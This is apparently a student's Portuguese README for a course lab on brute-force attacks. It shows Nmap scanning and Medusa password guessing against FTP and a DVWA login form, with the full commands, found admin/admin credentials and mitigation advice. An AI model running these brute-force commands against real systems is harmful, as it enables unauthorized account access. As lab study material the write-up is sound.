# desafio-bruteforce-medusa
Desafio DIO – Ataque Brute Force com Medusa

Objetivo: Documentar ataques de força bruta utilizando o Medusa, DVWA e Kali Linux.

Ferramentas utilizadas:Kali Linux,Medusa,DVWA (Damn Vulnerable Web Application) e Nmap

Ambiente Utilizado: ali Linux, DVWA rodando em máquina virtual / Docker / servidor local,Medusa 2.2, Nmap e Wordlists utilizadas: rockyou.txt.

1. Varredura inicial com Nmap
nmap -sV -p- <198.162.56.102>

Objetivo:Identificar portas abertas,descobrir versões de serviços, mapear possíveis vetores para brute force

serviços encontrados:porta 21 (FTP), porta 22 (SSH) e porta 80 (Apache / DVWA)

Ataque de Força Bruta com Medusa
Ataque FTP: medusa -h <198.162.56.102> -u admin -P /usr/share/wordlists/rockyou.txt -M ftp
ACCOUNT FOUND: [ftp] Host: 198.162.56.102 User: admin Password: admin
Ataque: HTPP: medusa -h <198.162.56.102> -u admin -P wordlist.txt -M http -m FORM:"login" -m FORM-DATA:"username=^USER^&password=^PASS^" -m DENY-SIGNAL:"Login failed"

FORM:informa o nome do formulário
FORM-DATA:parâmetros enviados
DENY-SIGNAL:palavra que indica falha no login

ACCOUNT FOUND: [http] Host: 198.162.56.102 User: admin Password: admin

Senha FTP encontrada: admin
Senha HTTP encontrada no DVWA: admin
Serviços vulneráveis detectados: FTP sem criptografia e página de login sem proteção contra brute force.

Medidas de Mitigação: Bloquear tentativas repetidas, habilitar autenticação em 2 fatores, desabilitar serviços desnecessários, utilizar senhas fortes e políticas de expiração, monitorar logs de acesso, restringir IPs por firewall

/
├── README.md
├── wordlist.rockyou.txt

Conclusão: Este desafio permitiu compreender na prática como ataques de força bruta funcionam e como ferramentas como Nmap e Medusa podem identificar e explorar serviços vulneráveis.
Também reforçou a importância de ambientes seguros, boas práticas de autenticação e medidas de proteção contra ataques automatizados.
(é minha primeira vez usando o github, não sei se fiz certo, mas tentei se tiver alguma correção posso fazer aqui)
